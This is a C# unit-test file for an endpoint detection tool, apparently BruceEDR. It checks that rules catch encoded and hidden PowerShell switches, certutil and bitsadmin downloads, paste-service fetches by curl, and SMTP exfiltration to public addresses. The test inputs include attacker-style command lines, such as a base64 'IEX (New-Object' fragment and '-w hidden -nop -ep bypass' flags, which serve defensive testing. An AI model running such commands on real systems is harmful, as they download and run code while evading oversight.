using BruceEDR.Detection;
using Xunit;
using static BruceEDR.Tests.FirstInstallScoreTests;

namespace BruceEDR.Tests;

/// <summary>
/// 3.11.2 rule fixes: slash and dash switch spellings, a URL that is only text in a script or document is not a contact, curl
/// -F is case-sensitive, mail to a private address is not exfiltration. Pids and paths are invented; nothing on this PC is opened.
/// </summary>
[Collection(ReplayAloneCollection.Name)]
public sealed class RuleHotfixTests
{
    private const string Sys = @"C:\Windows\System32\";
    private const string Ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
    private const int Pid = 1000;

    private static bool Fired(Sim sim, string rule) => sim.Engine.SnapshotOne(Pid)!.ReasonLog.Any(r => r.RuleId == rule);

    private static Sim Run(string name, string image, string cmd)
    {
        var sim = new Sim(Neutral);
        sim.Start(Pid, 900, name, image, SignedAdmin("Microsoft Windows", image), cmd, trusted: true);
        return sim;
    }

    [Theory]
    [InlineData("powershell.exe /enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "powershell-encoded-command")]
    [InlineData("powershell.exe -enc:SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "powershell-encoded-command")]
    [InlineData("powershell.exe -w:hidden -nop", "powershell-stealth-flags")]
    [InlineData("powershell.exe /w 1 -File a.ps1", "powershell-stealth-flags")]
    [InlineData("powershell.exe /ep:bypass -File a.ps1", "powershell-stealth-flags")]
    public void PowerShell_switches_written_with_a_slash_or_a_colon_are_still_seen(string cmd, string rule)
        => Assert.True(Fired(Run("powershell.exe", Ps, cmd), rule), cmd);

    [Fact]
    public void An_encoded_looking_word_that_is_not_a_switch_does_not_fire()
        => Assert.False(Fired(Run("powershell.exe", Ps, "powershell.exe -File C:\\a\\x-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"), "powershell-encoded-command"));

    [Fact]
    public void Certutil_and_bitsadmin_slash_switches_are_seen()
    {
        Assert.True(Fired(Run("certutil.exe", Sys + "certutil.exe", "certutil.exe /urlcache /f https://example.test/a.bin a.bin"), "certutil-remote-download"));
        Assert.True(Fired(Run("bitsadmin.exe", Sys + "bitsadmin.exe", "bitsadmin.exe -transfer j https://example.test/a.bin C:\\a.bin"), "bitsadmin-transfer"));
    }

    [Fact]
    public void A_paste_service_url_in_a_script_body_is_not_a_contact_but_on_a_command_line_it_is()
    {
        var script = new Sim(Neutral);
        script.Start(Pid, 900, "powershell.exe", Ps, SignedAdmin("Microsoft Windows", Ps), "powershell.exe -File C:\\Users\\alex\\a.ps1", trusted: true);
        script.Script(Pid, "# docs: see https://pastebin.com/abc for the notes");
        Assert.False(Fired(script, "paste-service-contact"));

        Assert.True(Fired(Run("curl.exe", Sys + "curl.exe", "curl.exe https://pastebin.com/raw/abc"), "paste-service-contact"));
    }

    [Fact]
    public void Mail_to_a_private_address_from_a_script_host_is_not_exfiltration_but_to_a_public_one_is()
    {
        foreach (var (ip, expected) in new[] { ("192.168.1.20", false), ("10.0.0.5", false), ("127.0.0.1", false), ("203.0.113.9", true) })
        {
            var sim = Run("powershell.exe", Ps, "powershell.exe -File C:\\Users\\alex\\mail.ps1");
            sim.Net(Pid, ip, 587);
            Assert.True(Fired(sim, "exfil-over-smtp-from-script-host") == expected, ip);
        }
    }
}
